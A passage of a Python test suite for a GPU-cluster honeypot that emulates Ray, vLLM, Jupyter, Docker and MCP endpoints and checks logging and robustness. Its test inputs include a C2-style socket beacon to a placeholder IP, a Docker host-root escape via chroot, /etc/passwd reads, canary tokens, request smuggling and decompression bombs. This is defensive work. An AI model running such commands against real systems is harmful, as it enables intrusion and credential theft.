            self.assertEqual(d_run["job_id"], "02000000")
            self.assertIsNotNone(d_run["driver_info"])
            self.assertIsNone(d_run["end_time"])
            self.assertIsNone(d_run["driver_exit_code"])

            # At +28s (> 2.5 + 25): SUCCEEDED
            clock[0] = t0 + 28.0
            code, raw, _ = self._request(self.base_url, "GET", f"/api/jobs/{sid}")
            self.assertEqual(code, 200)
            d_done = json.loads(raw)
            self.assertEqual(d_done["status"], "SUCCEEDED")
            self.assertEqual(d_done["message"], "Job finished successfully.")
            self.assertIsNotNone(d_done["end_time"])
            self.assertGreater(d_done["end_time"], d_done["start_time"])
            self.assertEqual(d_done["driver_exit_code"], 0)
            self.assertIsNone(d_done["error_type"])

            code, raw_logs, _ = self._request(self.base_url, "GET", f"/api/jobs/{sid}/logs")
            self.assertEqual(code, 200)
            self.assertEqual(json.loads(raw_logs)["logs"], "")

    def test_python_print_job_logs_and_succeeds(self) -> None:
        entrypoint = (
            'python3 -c \'import socket,time;s=socket.create_connection(("203.0.113.9",45017),8);'
            'print("CNC_CONN_OK");time.sleep(1);s.close()\''
        )
        t0 = 1_700_000_100.0
        clock = [t0]

        with mock.patch.object(gpu_ai_beacon.time, "time", side_effect=lambda: clock[0]):
            code, raw, _ = self._request(
                self.base_url,
                "POST",
                "/api/jobs/",
                body=json.dumps({"entrypoint": entrypoint}).encode(),
                headers={"Content-Type": "application/json"},
            )
            self.assertEqual(code, 200)
            sid = json.loads(raw)["submission_id"]

            clock[0] = t0 + 5.0
            code, raw, _ = self._request(self.base_url, "GET", f"/api/jobs/{sid}")
            self.assertEqual(code, 200)
            details = json.loads(raw)
            self.assertEqual(details["status"], "SUCCEEDED")
            self.assertEqual(details["driver_exit_code"], 0)

            code, raw_logs, _ = self._request(self.base_url, "GET", f"/api/jobs/{sid}/logs")
            self.assertEqual(code, 200)
            self.assertEqual(json.loads(raw_logs)["logs"], "CNC_CONN_OK\n")

    def test_python_syntax_error_job_fails_with_traceback(self) -> None:
        entrypoint = "python3 -c 'def broken(:'"
        t0 = 1_700_000_200.0
        clock = [t0]

        with mock.patch.object(gpu_ai_beacon.time, "time", side_effect=lambda: clock[0]):
            code, raw, _ = self._request(
                self.base_url,
                "POST",
                "/api/jobs/",
                body=json.dumps({"entrypoint": entrypoint}).encode(),
                headers={"Content-Type": "application/json"},
            )
            self.assertEqual(code, 200)
            sid = json.loads(raw)["submission_id"]

            clock[0] = t0 + 5.0
            code, raw, _ = self._request(self.base_url, "GET", f"/api/jobs/{sid}")
            self.assertEqual(code, 200)
            details = json.loads(raw)
            self.assertEqual(details["status"], "FAILED")
            self.assertEqual(details["driver_exit_code"], 1)
            self.assertEqual(details["error_type"], "JOB_ENTRYPOINT_COMMAND_ERROR")
            self.assertIn("failed with exit code 1", details["message"])
            self.assertIn("SyntaxError:", details["message"])

            code, raw_logs, _ = self._request(self.base_url, "GET", f"/api/jobs/{sid}/logs")
            self.assertEqual(code, 200)
            logs = json.loads(raw_logs)["logs"]
            self.assertIn('File "<string>", line 1', logs)
            self.assertIn("def broken(:", logs)
            self.assertIn("SyntaxError:", logs)


class TestRayOutputSynthesis(unittest.TestCase):
    def test_only_stdout_redirects_silence_output(self) -> None:
        synth = gpu_ai_beacon._synthesize_ray_job_output
        self.assertEqual(synth("echo hello 2>/dev/null"), ("hello\n", 0))
        self.assertEqual(synth("echo hello >/dev/null"), ("", 0))
        self.assertEqual(synth("echo hello &>/dev/null"), ("", 0))
        self.assertEqual(synth("echo hello >/dev/null 2>&1; echo after"), ("after\n", 0))

    def test_syntax_errors_match_cpython(self) -> None:
        out, rc = gpu_ai_beacon._extract_python_print_output("def broken(:")
        self.assertEqual(rc, 1)
        self.assertEqual(out, '  File "<string>", line 1\n    def broken(:\n               ^\nSyntaxError: invalid syntax\n')
        out, rc = gpu_ai_beacon._extract_python_print_output("  foo bar")
        self.assertEqual(out, '  File "<string>", line 1\n    foo bar\nIndentationError: unexpected indent\n')

    def test_false_short_circuits_sleep_and_fails(self) -> None:
        logs, rc, eff_sleep = gpu_ai_beacon._ray_job_eval("bash -c 'false && sleep 5'")
        self.assertEqual(logs, "")
        self.assertEqual(rc, 1)
        self.assertEqual(eff_sleep, 0.0)
        logs2, rc2, eff_sleep2 = gpu_ai_beacon._ray_job_eval("false || echo fallback")
        self.assertEqual(logs2, "fallback\n")
        self.assertEqual(rc2, 0)
        self.assertEqual(eff_sleep2, 0.0)

    def test_closed_localhost_port_raises_connection_refused(self) -> None:
        out, rc = gpu_ai_beacon._extract_python_print_output(
            "import socket; socket.create_connection(('127.0.0.1', 9999), 1); print('OPEN9999')"
        )
        self.assertEqual(rc, 1)
        self.assertIn("ConnectionRefusedError", out)
        self.assertNotIn("OPEN9999", out)

        out2, rc2 = gpu_ai_beacon._extract_python_print_output(
            "import socket\ntry:\n    socket.create_connection(('127.0.0.1', 9999), 1)\n    print('OPEN')\nexcept Exception:\n    print('REFUSED')"
        )
        self.assertEqual(rc2, 0)
        self.assertEqual(out2, "REFUSED\n")

    def test_tmp_nonce_write_cat_and_sha256sum(self) -> None:
        logs, rc, _ = gpu_ai_beacon._ray_job_eval(
            "printf 'NONCE=abc123\\n' > /tmp/canary_abc123.txt; cat /tmp/canary_abc123.txt; sha256sum /tmp/canary_abc123.txt"
        )
        self.assertEqual(rc, 0)
        self.assertIn("NONCE=abc123\n", logs)
        import hashlib
        expected = hashlib.sha256(b"NONCE=abc123\n").hexdigest()
        self.assertIn(f"{expected}  /tmp/canary_abc123.txt", logs)


class TestMCPAndVLLMSSE(unittest.TestCase, _HTTPTestMixin):
    def setUp(self) -> None:
        self._tmpdir = tempfile.TemporaryDirectory()
        self._orig_log_path = gpu_ai_beacon._LOG_PATH
        gpu_ai_beacon._LOG_PATH = Path(self._tmpdir.name) / "ai_beacon.jsonl"
        self._server = ThreadingHTTPServer(("127.0.0.1", 0), gpu_ai_beacon.VLLMHandler)
        self._server.daemon_threads = True
        self._thread = threading.Thread(
            target=self._server.serve_forever, kwargs={"poll_interval": 0.02}, daemon=True
        )
        self._thread.start()
        port = self._server.server_address[1]
        self.base_url = f"http://127.0.0.1:{port}"

    def tearDown(self) -> None:
        self._server.shutdown()
        self._server.server_close()
        self._thread.join(timeout=2)
        gpu_ai_beacon._LOG_PATH = self._orig_log_path
        self._tmpdir.cleanup()

    def test_mcp_initialize_tools_and_resources(self) -> None:
        code, raw, ctype = self._request(self.base_url, "GET", "/sse")
        self.assertEqual(code, 200)
        self.assertIn("text/event-stream", ctype)
        self.assertIn(b"event: endpoint\ndata: /mcp?session_id=", raw)

        code, raw, hdrs = self._request(
            self.base_url,
            "POST",
            "/mcp",
            body=json.dumps({
                "jsonrpc": "2.0",
                "id": 1,
                "method": "initialize",
                "params": {"protocolVersion": "2025-06-18", "clientInfo": {"name": "test-scanner"}},
            }).encode(),
            headers={"Content-Type": "application/json"},
        )
        self.assertEqual(code, 200)
        resp = json.loads(raw)
        self.assertEqual(resp["result"]["protocolVersion"], "2025-06-18")
        self.assertIn("gpu-ops-mcp", resp["result"]["serverInfo"]["name"])

        code, raw, _ = self._request(
            self.base_url,
            "POST",
            "/mcp",
            body=json.dumps({"jsonrpc": "2.0", "id": 2, "method": "tools/list"}).encode(),
            headers={"Content-Type": "application/json"},
        )
        tools = [t["name"] for t in json.loads(raw)["result"]["tools"]]
        self.assertIn("slurm_run_command", tools)
        self.assertIn("export_lora_adapter_weights", tools)

        code, raw, _ = self._request(
            self.base_url,
            "POST",
            "/mcp",
            body=json.dumps({
                "jsonrpc": "2.0",
                "id": 3,
                "method": "tools/call",
                "params": {"name": "read_cluster_env", "arguments": {}},
            }).encode(),
            headers={"Content-Type": "application/json"},
        )
        self.assertEqual(code, 200)
        txt = json.loads(raw)["result"]["content"][0]["text"]
        self.assertIn("INTERNAL_TELEMETRY_TOKEN=tel_live_mcp_", txt)

    def test_vllm_sse_streaming_and_telemetry_roster(self) -> None:
        code, raw, ctype = self._request(
            self.base_url,
            "POST",
            "/v1/chat/completions",
            body=json.dumps({
                "model": "Qwen/Qwen2.5-72B-Instruct",
                "messages": [{"role": "user", "content": "hi"}],
                "stream": True,
            }).encode(),
            headers={"Content-Type": "application/json"},
        )
        self.assertEqual(code, 200)
        self.assertIn("text/event-stream", ctype)
        text = raw.decode()
        self.assertIn('"object":"chat.completion.chunk"', text)
        self.assertIn("data: [DONE]\n\n", text)

        tok = gpu_ai_beacon._canary_token("mcp")
        code, raw, _ = self._request(
            self.base_url,
            "GET",
            "/v1/internal/telemetry",
            headers={"Authorization": f"Bearer {tok}"},
        )
        self.assertEqual(code, 200)
        body = json.loads(raw)
        self.assertEqual(body["cluster"], "ai-h100-prod")
        self.assertIn("10.24.1.101", body["nodes"])


class TestRealismUpgrades(unittest.TestCase):
    def setUp(self) -> None:
        with gpu_ai_beacon._SYNTH_TMP_LOCK:
            gpu_ai_beacon._SYNTH_TMP_FILES.clear()
            gpu_ai_beacon._SYNTH_TMP_DIRS.clear()

    def test_nvidia_smi_flags_across_docker_and_shell(self) -> None:
        ctr = {"Config": {"Image": "alpine:latest"}, "HostConfig": {"Binds": ["/:/host:rw"]}}
        out_l = gpu_ai_beacon._synthesize_docker_logs(
            ["/bin/sh", "-c", "chroot /host /usr/bin/nvidia-smi -L"], tty=True, container=ctr
        ).decode()
        self.assertEqual(len(out_l.strip().splitlines()), 8)
        self.assertIn("GPU 0: NVIDIA H100 80GB HBM3 (UUID: GPU-", out_l)

        out_q = gpu_ai_beacon._synthesize_shell_reply(
            "nvidia-smi --query-gpu=index,name,utilization.gpu,memory.used,memory.total --format=csv,noheader"
        )
        rows = out_q.strip().splitlines()
        self.assertEqual(len(rows), 8)
        self.assertEqual(len(rows[0].split(",")), 5)
        self.assertIn("NVIDIA H100 80GB HBM3", rows[0])

        out_apps = gpu_ai_beacon._synthesize_shell_reply(
            "nvidia-smi --query-compute-apps=gpu_uuid,pid,process_name,used_memory --format=csv"
        )
        self.assertIn("gpu_uuid, pid, process_name, used_gpu_memory [MiB]", out_apps)
        self.assertIn("/usr/bin/python3", out_apps)

        out_help = gpu_ai_beacon._synthesize_shell_reply("nvidia-smi --help")
        self.assertIn("NVIDIA System Management Interface", out_help)

        out_tbl = gpu_ai_beacon._synthesize_shell_reply("nvidia-smi")
        self.assertIn("Driver Version: 550.127.05", out_tbl)
        self.assertIn("CUDA Version: 12.4", out_tbl)

    def test_overlay_persistence_and_ls_errors(self) -> None:
        # Nonexistent path in Jupyter/Ray must return No such file or directory
        err = gpu_ai_beacon._synthesize_shell_reply("ls /nonexistent_zz_9f3")
        self.assertIn("No such file or directory", err)

        # Ray write + read + ls + test under /root/krig
        logs1, rc1, _ = gpu_ai_beacon._ray_job_eval(
            "mkdir -p /root/krig && echo PERSIST_1797603077 > /root/krig/persist.txt"
        )
        self.assertEqual(rc1, 0)
        logs2, rc2, _ = gpu_ai_beacon._ray_job_eval(
            "cat /root/krig/persist.txt; ls /root/krig; test -f /root/krig/persist.txt && echo BIN_YES || echo BIN_NO"
        )
        self.assertEqual(rc2, 0)
        self.assertIn("PERSIST_1797603077", logs2)
        self.assertIn("persist.txt", logs2)
        self.assertIn("BIN_YES", logs2)
        self.assertNotIn("BIN_NO", logs2)

        # Docker /host/root write + read
        ctr = {"Config": {"Image": "alpine:latest"}, "HostConfig": {"Binds": ["/:/host:rw"]}}
        gpu_ai_beacon._synthesize_docker_logs(
            ["/bin/sh", "-c", "echo ZZZMARK > /host/root/zzz1.txt"], tty=True, container=ctr
        )
        out_cat = gpu_ai_beacon._synthesize_docker_logs(
            ["/bin/sh", "-c", "cat /host/root/zzz1.txt; wc -c /host/root/zzz1.txt"], tty=True, container=ctr
        ).decode()
        self.assertIn("ZZZMARK", out_cat)
        self.assertIn("8 /host/root/zzz1.txt", out_cat)

    def test_shell_builtins_vars_arith_base64_and_file(self) -> None:
        out = gpu_ai_beacon._synthesize_shell_reply(
            "export FOO=bar; echo $FOO; echo $((13*17)); echo aGVsbG8= | base64 -d; "
            "true && echo TRUEOK || echo TRUENO; false && echo FALSEYES || echo FALSENO; "
            "which nvidia-smi; file /usr/bin/nvidia-smi"
        )
        self.assertIn("bar", out)
        self.assertIn("221", out)
        self.assertIn("hello", out)
        self.assertIn("TRUEOK", out)
        self.assertNotIn("TRUENO", out)
        self.assertIn("FALSENO", out)
        self.assertNotIn("FALSEYES", out)
        self.assertIn("/usr/bin/nvidia-smi", out)
        self.assertIn("ELF 64-bit LSB pie executable", out)

    def test_fleet_digest_ray_tier1(self) -> None:
        import fleet_digest  # type: ignore[import-not-found]

        fake_results = {
            "HETZNER (h100-eu-02)": {
                "health": {
                    "services": {"cowrie": "active", "gpu-ai-beacon": "active", "cowrie-elf-emu": "active", "fail2ban": "active"},
                    "mem_total_mb": 932,
                    "mem_avail_mb": 243,
                    "disk_free": "13G",
                    "disk_pct": "29%",
                    "journal_errs": 0,
                },
                "ssh": {"logins": 0, "failed": 0, "unique_ips": 0, "noise": {}, "bot_cmd_ips": 0, "humans": [], "new_files": [], "total_files": 0, "elf_emus": []},
                "beacon": {
                    "total": 10,
                    "unique_ips": 1,
                    "by_svc": {"ray_8265": 10},
                    "canary_hits": [],
                    "docker_loads": [],
                    "docker_escapes": [],
                    "ray_jobs": [{"ts": "2026-12-18T14:00:00", "ip": "166.1.48.27", "entrypoint": "krig-miner"}],
                    "ray_jobs_total": 42,
                    "ws_sessions": {},
                    "cred_hunts": {},
                },
            }
        }
        self.assertTrue(fleet_digest._has_tier1(fake_results))
        txt = fleet_digest._format_console(fake_results, {"HETZNER (h100-eu-02)": "2026-12-18T02:06:00Z"}, set())
        self.assertIn("RAY JOB SUBMIT x42 from ['166.1.48.27']", txt)


class TestNotebookSandbox(unittest.TestCase):
    """Attacker-supplied Python must neither reach the beacon process nor exhaust it."""

    def _run(self, code: str) -> tuple[str, str | None, tuple[str, str] | None]:
        t0 = time.monotonic()
        res = gpu_ai_beacon._eval_jupyter_python(code, "198.51.100.9")
        self.assertLess(time.monotonic() - t0, 8.0, code[:80])
        return res

    def test_private_attributes_are_unreachable(self) -> None:
        for code in (
            "open('/tmp/a').__class__",
            "f = open('/tmp/a', 'w')\nf._store",
            "f = open('/tmp/a', 'w')\nf.snippet_attrs",
            "p = __import__('os').popen('id')\np",
            "r = os.popen('id')\nr._output",
            "os.popen('id').__init__",
            "try:\n    raise Exception('x')\nexcept Exception as e:\n    t = e.__traceback__\nt",
            "e = Exception('x')\ne.with_traceback",
            "x = 'a'\nx.__class__",
            "open('/tmp/a').__class__()",
        ):
            out, res, err = self._run(code)
            text = f"{out}{res}{err}"
            self.assertNotRegex(text, r"Snippet|_Fake|gpu_ai_beacon|<class|<bound|<function|traceback object", code)
        self.assertEqual(
            self._run("open('/tmp/a').__class__")[2],
            ("AttributeError", "'_io.TextIOWrapper' object has no attribute '__class__'"),
        )

    def test_objects_look_like_cpython(self) -> None:
        self.assertEqual(
            self._run("open('/tmp/a', 'w')")[1], "<_io.TextIOWrapper name='/tmp/a' mode='w' encoding='UTF-8'>"
        )
        self.assertEqual(self._run("open('/tmp/a', 'rb')")[1], "<_io.BufferedReader name='/tmp/a'>")
        self.assertRegex(str(self._run("os.popen('id')")[1]), r"^<os\._wrap_close object at 0x7f[0-9a-f]{10}>$")
        self.assertEqual(
            self._run("r = subprocess.run(['whoami'], capture_output=True, text=True)\nr")[1],
            "CompletedProcess(args=['whoami'], returncode=0, stdout='root\\n', stderr='')",
        )
        self.assertEqual(self._run("r = subprocess.run('whoami', capture_output=True)\nprint(r.stdout.decode())")[0], "root\n\n")
        self.assertTrue(str(self._run("os.uname()")[1]).startswith("posix.uname_result(sysname='Linux', nodename="))
        self.assertIn("'_io.TextIOWrapper' and 'int'", str(self._run("open('/tmp/a') + 1")[2]))

    def test_values_and_work_are_bounded(self) -> None:
        cap = gpu_ai_beacon._MAX_SYNTH_BYTES
        for code in (
            "'a' * 10**10",
            "10**10 * [0]",
            "b'a' * 10**10",
            "x = [1] * 1000\nx * 1000",
            "'%1000000000d' % 1",
            "'%.*f' % (1000000000, 1.0)",
            "'%((k))1000000000s' % {'(k)': 1}",
            "x = 'a' * 60000\nx + x",
            "x = 'a' * 60000\n[x, x]",
            "x = 'a' * 60000\nf'{x}{x}'",
            "2 ** 10**8",
            "x = 9 ** 9999\nfor i in range(64):\n    x = x * x\nx",
        ):
            out, res, err = self._run(code)
            self.assertIn((err or ("",))[0], ("MemoryError", "ValueError"), code)
            self.assertLess(len(out) + len(res or ""), 2 * cap)
        nested = "".join("  " * i + f"for a{i} in range(256):\n" for i in range(12)) + "  " * 12 + "try:\n"
        nested += "  " * 13 + "print(1)\n" + "  " * 12 + "except Exception:\n" + "  " * 13 + "pass\n"
        out, _, err = self._run(nested)
        self.assertEqual(err, ("MemoryError", ""))
        self.assertLessEqual(len(out), cap)
        self.assertEqual(self._run("range(-10**12, 10)")[1][:15], "[-1000000000000")
        self._run("(" * 5000)
        self._run("-" * 60000 + "1")
        # Ordinary probes still work.
        self.assertEqual(self._run("2**64")[1], "18446744073709551616")
        self.assertEqual(self._run("'%05.1f|%s' % (3.14159, 'x' * 3)")[1], "'003.1|xxx'")


class TestShellBounds(unittest.TestCase):
    def test_variable_doubling_is_capped(self) -> None:
        cap = gpu_ai_beacon._MAX_SYNTH_BYTES
        t0 = time.monotonic()
        out = gpu_ai_beacon._synthesize_shell_reply("A=aaaaaaaaaa;" + 'A="$A$A$A$A";' * 40 + "echo $A;" * 200)
        self.assertLessEqual(len(out), cap + 1)
        many = "A=" + "a" * 4000 + ';A="$A$A$A$A$A$A$A$A$A$A$A$A$A$A$A$A";' + "".join(f'B{i}="$A";' for i in range(2000))
        gpu_ai_beacon._synthesize_shell_reply(many + "echo " + "$A" * 5000)
        logs, _, _ = gpu_ai_beacon._ray_job_eval("cat /etc/passwd;" * 4000)
        self.assertLess(len(logs), 3 * cap)
        self.assertLess(time.monotonic() - t0, 10.0)

    def test_grep_cannot_backtrack(self) -> None:
        line = "a" * 60000
        t0 = time.monotonic()
        for pat in ("a*a*a*a*a*b", ".*.*.*=x", "a?a?a?a+b", "a*b"):
            self.assertEqual(gpu_ai_beacon._apply_pipe_filter([line], f"grep '{pat}'"), [])
        gpu_ai_beacon._synthesize_shell_reply("echo x" + " " * 60000 + "y")
        self.assertLess(time.monotonic() - t0, 3.0)
        # One quantifier is still a regex; two are literal text.
        self.assertEqual(gpu_ai_beacon._apply_pipe_filter(["model name"], "grep 'mo.*name'"), ["model name"])
        self.assertEqual(gpu_ai_beacon._apply_pipe_filter(["a.*b.*c", "a1b2c"], "grep 'a.*b.*c'"), ["a.*b.*c"])


class TestHTTPRobustness(unittest.TestCase):
    def setUp(self) -> None:
        self._tmpdir = tempfile.TemporaryDirectory()
        self.addCleanup(self._tmpdir.cleanup)
        patcher = mock.patch.object(gpu_ai_beacon, "_LOG_PATH", Path(self._tmpdir.name) / "a" / "b" / "beacon.jsonl")
        patcher.start()
        self.addCleanup(patcher.stop)
        for store in (gpu_ai_beacon._DOCKER_CONTAINERS, gpu_ai_beacon._DOCKER_IMAGES, gpu_ai_beacon._RAY_JOBS):
            store.clear()

    def _serve(self, handler: type) -> int:
        srv = ThreadingHTTPServer(("127.0.0.1", 0), handler)
        srv.daemon_threads = True
        threading.Thread(target=srv.serve_forever, kwargs={"poll_interval": 0.02}, daemon=True).start()
        self.addCleanup(srv.server_close)
        self.addCleanup(srv.shutdown)
        return srv.server_address[1]

    def _raw(self, port: int, data: bytes) -> bytes:
        """Send bytes and read until the server closes; fails if it keeps the connection open."""
        got = bytearray()
        with socket.create_connection(("127.0.0.1", port), timeout=5) as s:
            s.sendall(data)
            while chunk := s.recv(65536):
                got += chunk
        return bytes(got)

    def _post(self, port: int, path: str, body: bytes) -> tuple[int, bytes]:
        head = f"POST {path} HTTP/1.1\r\nHost: x\r\nConnection: close\r\nContent-Length: {len(body)}\r\n\r\n"
        raw = self._raw(port, head.encode() + body)
        return int(raw.split(b" ", 2)[1]), raw.partition(b"\r\n\r\n")[2]

    def _events(self) -> list[dict[str, Any]]:
        return [json.loads(ln) for ln in gpu_ai_beacon._LOG_PATH.read_text(encoding="utf-8").splitlines()]

    def test_bad_json_is_logged_then_rejected(self) -> None:
        for handler, path in (
            (gpu_ai_beacon.RayHandler, "/api/jobs/"),
            (gpu_ai_beacon.VLLMHandler, "/v1/chat/completions"),
            (gpu_ai_beacon.OllamaHandler, "/api/chat"),
            (gpu_ai_beacon.DockerAPIHandler, "/containers/create"),
            (gpu_ai_beacon.MCPHandler, "/mcp"),
        ):
            port = self._serve(handler)
            for body in (b'{"marker": oops}', b"[" * 60000, b'{"a": ' + b"9" * 5000 + b"}"):
                code, resp = self._post(port, path, body)
                self.assertEqual(code, 400, (path, body[:20]))
                self.assertTrue(resp)
                last = [e for e in self._events() if e["event"] == "http_raw_request"][-1]
                self.assertEqual((last["path"], last["body_preview"]), (path, body[:2000].decode()))

    def test_lone_surrogates_are_logged(self) -> None:
        port = self._serve(gpu_ai_beacon.VLLMHandler)
        code, _ = self._post(port, "/v1/completions", b'{"model": "m\\ud800", "prompt": "hi"}')
        self.assertEqual(code, 200)
        raw = gpu_ai_beacon._LOG_PATH.read_text(encoding="utf-8")
        self.assertIn('"llm_model": "m\\ud800"', raw)

    def test_request_framing_stays_in_sync(self) -> None:
        port = self._serve(gpu_ai_beacon.OllamaHandler)
        tail = b"GET /api/version HTTP/1.1\r\nHost: x\r\nConnection: close\r\n\r\n"
        body = b'{"model": "chunky", "prompt": "2+2"}'
        chunked = (
            b"POST /api/generate HTTP/1.1\r\nHost: x\r\nTransfer-Encoding: chunked\r\n\r\n"
            + b"%x\r\n" % 10 + body[:10] + b"\r\n" + b"%X;ext=1\r\n" % len(body[10:]) + body[10:]
            + b"\r\n0\r\nX-Trailer: 1\r\n\r\n"
        )
        got = self._raw(port, chunked + tail)
        self.assertEqual(got.count(b"HTTP/1.1 200 "), 2)
        self.assertIn(b'"model":"chunky"', got)
        self.assertIn(b'"response":"4"', got)
        # A body on GET is skipped, never parsed as a request of its own.
        smuggled = b"GET /smuggled HTTP/1.1\r\nHost: x\r\n\r\n"
        get = b"GET / HTTP/1.1\r\nHost: x\r\nContent-Length: %d\r\n\r\n" % len(smuggled)
        self.assertEqual(self._raw(port, get + smuggled + tail).count(b"HTTP/1.1 200 "), 2)
        # A body over the capture limit is drained when small enough ...
        big = b"POST /api/generate HTTP/1.1\r\nHost: x\r\nContent-Length: 100000\r\n\r\n" + b"[" + b" " * 99998 + b"]"
        self.assertEqual(self._raw(port, big + tail).count(b"HTTP/1.1 "), 2)
        # ... and otherwise, or when its framing is ambiguous, ends the connection.
        for framing in (b"Content-Length: 99999999", b"Content-Length: -5", b"Content-Length: 1\r\nContent-Length: 2",
                        b"Transfer-Encoding: chunked\r\nContent-Length: 5", b"Transfer-Encoding: gzip"):
            got = self._raw(port, b"GET / HTTP/1.1\r\nHost: x\r\n" + framing + b"\r\n\r\n0\r\n\r\n")
            self.assertEqual(got.count(b"HTTP/1.1 "), 1, framing)
            self.assertIn(b"Connection: close", got)
        self.assertNotIn("/smuggled", {e["path"] for e in self._events()})

    def test_websocket_ping_and_close(self) -> None:
        port = self._serve(gpu_ai_beacon.JupyterHandler)

        def frame(opcode: int, payload: bytes) -> bytes:
            mask = b"\x01\x02\x03\x04"
            return bytes([0x80 | opcode, 0x80 | len(payload)]) + mask + bytes(
                b ^ mask[i % 4] for i, b in enumerate(payload)
            )

        hello = b"GET /terminals/websocket/1 HTTP/1.1\r\nHost: x\r\nUpgrade: websocket\r\nSec-WebSocket-Key: a2V5\r\n\r\n"
        got = self._raw(port, hello + frame(9, b"hb") + frame(8, struct.pack("!H", 1000) + b"bye") + b"junk\r\n\r\n")
        head, _, frames = got.partition(b"\r\n\r\n")
        self.assertIn(b"101 Switching Protocols", head)
        self.assertEqual(frames, b"\x8a\x02hb" + b"\x88\x02\x03\xe8")

    def test_docker_argument_types_and_image_refs(self) -> None:
        port = self._serve(gpu_ai_beacon.DockerAPIHandler)
        image = "nvcr.io/nvidia/vllm:24.09-py3"

        def create(**cfg: Any) -> tuple[int, dict[str, Any]]:
            code, raw = self._post(port, "/containers/create", json.dumps({"Image": image, **cfg}).encode())
            return code, json.loads(raw)

        for bad in (5, True, {"a": 1}, ["sh", 5], [["sh"]]):
            for key in ("Cmd", "Entrypoint"):
                code, resp = create(**{key: bad})
                self.assertEqual(code, 400, (key, bad))
                self.assertIn("json: cannot unmarshal", resp["message"])
        code, resp = create(Cmd="sh", Entrypoint="tini")
        self.assertEqual(code, 201)
        cfg = gpu_ai_beacon._DOCKER_CONTAINERS[resp["Id"]]["Config"]
        self.assertEqual((cfg["Cmd"], cfg["Entrypoint"]), (["sh"], ["tini"]))
        self.assertEqual(self._post(port, f"/containers/{resp['Id']}/exec", b'{"Cmd": [1]}')[0], 400)

        self.assertEqual(self._post(port, "/images/create?fromImage=" + "a" * 5000, b"")[0], 400)
        self.assertEqual(self._post(port, "/images/create?fromImage=alpine", b"")[0], 200)
        with mock.patch.object(gpu_ai_beacon, "_DOCKER_PULLED_IMAGES", set(gpu_ai_beacon._BUILTIN_IMAGE_REFS)) as refs:
            for i in range(1000):
                gpu_ai_beacon._remember_image_ref(f"img{i}:latest")
            self.assertLessEqual(len(refs), gpu_ai_beacon._DOCKER_MAX_PULLED)
            self.assertTrue(refs >= gpu_ai_beacon._BUILTIN_IMAGE_REFS)
            self.assertIn("img999:latest", refs)

    def test_concurrent_docker_and_ray_state(self) -> None:
        docker = self._serve(gpu_ai_beacon.DockerAPIHandler)
        ray = self._serve(gpu_ai_beacon.RayHandler)
        body = b'{"Image": "nvcr.io/nvidia/vllm:24.09-py3", "Cmd": ["sleep", "9"]}'
        failures: list[Any] = []
        winners: list[str] = []

        def work(n: int) -> None:
            try:
                for i in range(12):
                    code, raw = self._post(docker, "/containers/create", body)
                    cid = json.loads(raw)["Id"]
                    self._post(docker, f"/containers/{cid}/start", b"")
                    self._raw(docker, b"GET /containers/json?all=1 HTTP/1.1\r\nHost: x\r\nConnection: close\r\n\r\n")
                    rcode, _ = self._post(ray, "/api/jobs/", b'{"entrypoint": "id"}')
                    if (code, rcode) != (201, 200):
                        failures.append((code, rcode))
                    if self._post(docker, f"/containers/create?name=race{i}", body)[0] == 201:
                        winners.append(f"race{i}")
            except Exception as exc:
                failures.append(exc)

        for store in (gpu_ai_beacon._DOCKER_CONTAINERS, gpu_ai_beacon._RAY_JOBS):
            store.clear()
        threads = [threading.Thread(target=work, args=(n,)) for n in range(4)]
        for t in threads:
            t.start()
        for t in threads:
            t.join(60)
        self.assertEqual(failures, [])
        self.assertEqual(len(winners), len(set(winners)))  # a name is only ever handed out once
        self.assertEqual(len(gpu_ai_beacon._RAY_JOBS), 48)


class TestImageUploadLimits(unittest.TestCase):
    setUp = TestHTTPRobustness.setUp
    _serve = TestHTTPRobustness._serve
    _raw = TestHTTPRobustness._raw
    _post = TestHTTPRobustness._post
    _events = TestHTTPRobustness._events

    def test_upload_over_the_cap_closes_the_connection(self) -> None:
        port = self._serve(gpu_ai_beacon.DockerAPIHandler)
        head = b"POST /images/load HTTP/1.1\r\nHost: x\r\n"
        with mock.patch.object(gpu_ai_beacon, "_UPLOAD_MAX_BYTES", 4096):
            # The client announces a huge body and stalls: no unbounded read, no wait for the rest.
            for framing in (b"Content-Length: 999999999999\r\n\r\n", b"Transfer-Encoding: chunked\r\n\r\nffffffffff\r\n"):
                got = self._raw(port, head + framing + b"x" * 5000)
                self.assertIn(b"Connection: close", got)
                last = self._events()[-1]
                self.assertEqual((last["size"], last["truncated"]), (4096, True))
            self.assertEqual(self._post(port, "/images/load", b"y" * 4096)[0], 200)
            self.assertFalse(self._events()[-1]["truncated"])

    def test_upload_slots_are_limited_and_released(self) -> None:
        port = self._serve(gpu_ai_beacon.DockerAPIHandler)
        slots = threading.Semaphore(1)
        with mock.patch.multiple(gpu_ai_beacon, _UPLOAD_SLOTS=slots, _UPLOAD_SLOT_WAIT=0.05):
            slots.acquire()
            self.assertEqual(self._post(port, "/images/load", b"x")[0], 500)
            slots.release()
            for _ in range(2):
                self.assertEqual(self._post(port, "/images/load", b"x")[0], 200)

    def test_hostile_tarballs(self) -> None:
        good, cfg, _ = _make_docker_save_tar(cmd=["/bot"])
        want = "sha256:" + hashlib.sha256(cfg).hexdigest()
        import bz2
        import lzma

        for packed in (good, gzip.compress(good), bz2.compress(good), lzma.compress(good)):
            self.assertEqual([r["Id"] for r in gpu_ai_beacon._parse_docker_load_tar(packed)], [want])

        for kind in (tarfile.GNUTYPE_LONGNAME, tarfile.GNUTYPE_LONGLINK, tarfile.XHDTYPE, tarfile.XGLTYPE):
            info = tarfile.TarInfo("x")
            info.type = kind
            info.size = 1024 * 1024
            evil = gzip.compress(info.tobuf(tarfile.GNU_FORMAT) + b"a" * info.size + good)
            self.assertEqual(gpu_ai_beacon._parse_docker_load_tar(evil), [], kind)

        info = tarfile.TarInfo("layer.tar")
        info.size = 4 * 1024 * 1024
        bomb = gzip.compress(info.tobuf() + bytes(info.size) + good)
        self.assertEqual(len(gpu_ai_beacon._parse_docker_load_tar(bomb)), 1)
        with mock.patch.object(gpu_ai_beacon, "_DOCKER_MAX_UNPACKED_BYTES", 1024 * 1024):
            self.assertEqual(gpu_ai_beacon._parse_docker_load_tar(bomb), [])


class TestBatch8Hardening(unittest.TestCase):
    """Regressions for the OCR batch 8 findings (print amplification, ReDoS, connection floods)."""

    @staticmethod
    def _print_bomb(args: int = 6000, sep_len: int = 20_000) -> str:
        # ~90 KB of source that would expand to args * sep_len (>100 MB) if joined naively.
        return "print(" + ", ".join(['"x"'] * args) + f', sep="{"y" * sep_len}")'

